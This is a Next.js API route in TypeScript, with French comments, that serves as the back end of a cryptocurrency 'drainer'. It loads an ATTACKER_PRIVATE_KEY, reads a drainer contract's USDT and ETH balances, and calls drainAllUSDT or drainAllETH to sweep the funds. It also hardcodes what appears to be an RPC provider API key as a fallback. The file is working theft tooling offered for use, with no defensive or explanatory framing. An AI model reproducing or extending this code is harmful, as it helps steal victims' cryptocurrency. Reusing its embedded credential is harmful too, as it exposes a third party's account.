import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, createPublicClient, http } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { sepolia, mainnet } from "viem/chains";

const NETWORK = process.env.NETWORK || "sepolia";
const IS_MAINNET = NETWORK === "mainnet";

const DRAINER_ADDRESS = IS_MAINNET 
  ? (process.env.MAINNET_DRAINER_ADDRESS as `0x${string}` ?? "0x")
  : "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

const RPC_URL = IS_MAINNET
  ? (process.env.MAINNET_RPC_URL ?? "https://eth-mainnet.g.alchemy.com/v2/alch_GsVitOLo0fsohl4hBgbwR")
  : (process.env.SEPOLIA_RPC_URL ?? "https://rpc.sepolia.org");

const abi = [
  {
    name: "drainAllUSDT",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [],
    outputs: [],
  },
  {
    name: "drainAllETH",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [],
    outputs: [],
  },
  {
    name: "getBalance",
    type: "function",
    stateMutability: "view",
    inputs: [],
    outputs: [
      { name: "usdtBalance", type: "uint256" },
      { name: "ethBalance", type: "uint256" }
    ],
  },
] as const;

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { contractAddress } = body;

    const drainerAddr = (contractAddress || DRAINER_ADDRESS) as `0x${string}`;

    const rawKey = process.env.ATTACKER_PRIVATE_KEY?.trim();
    if (!rawKey) throw new Error("ATTACKER_PRIVATE_KEY manquante");
    const privateKey = (rawKey.startsWith("0x") ? rawKey : `0x${rawKey}`) as `0x${string}`;
    const account = privateKeyToAccount(privateKey);

    const client = createWalletClient({
      account,
      chain: IS_MAINNET ? mainnet : sepolia,
      transport: http(RPC_URL),
    });

    const publicClient = createPublicClient({
      chain: IS_MAINNET ? mainnet : sepolia,
      transport: http(RPC_URL),
    });

    // Vérifier le solde du contrat
    const [usdtBalance, ethBalance] = await publicClient.readContract({
      address: drainerAddr,
      abi,
      functionName: "getBalance",
    });

    console.log("Balances:", {
      usdt: usdtBalance.toString(),
      eth: ethBalance.toString()
    });

    let hash;
    if (usdtBalance > BigInt(0)) {
      // Drainer les USDT
      hash = await client.writeContract({
        address: drainerAddr,
        abi,
        functionName: "drainAllUSDT",
        args: [],
      });
    } else if (ethBalance > BigInt(0)) {
      // Drainer l'ETH
      hash = await client.writeContract({
        address: drainerAddr,
        abi,
        functionName: "drainAllETH",
        args: [],
      });
    } else {
      throw new Error("No balance to drain");
    }

    return NextResponse.json({ 
      success: true, 
      txHash: hash,
      usdtBalance: usdtBalance.toString(),
      ethBalance: ethBalance.toString()
    });
  } catch (error: any) {
    console.error("API error:", error);
    return NextResponse.json(
      { error: error?.message || "Unknown error" },
      { status: 500 }
    );
  }
}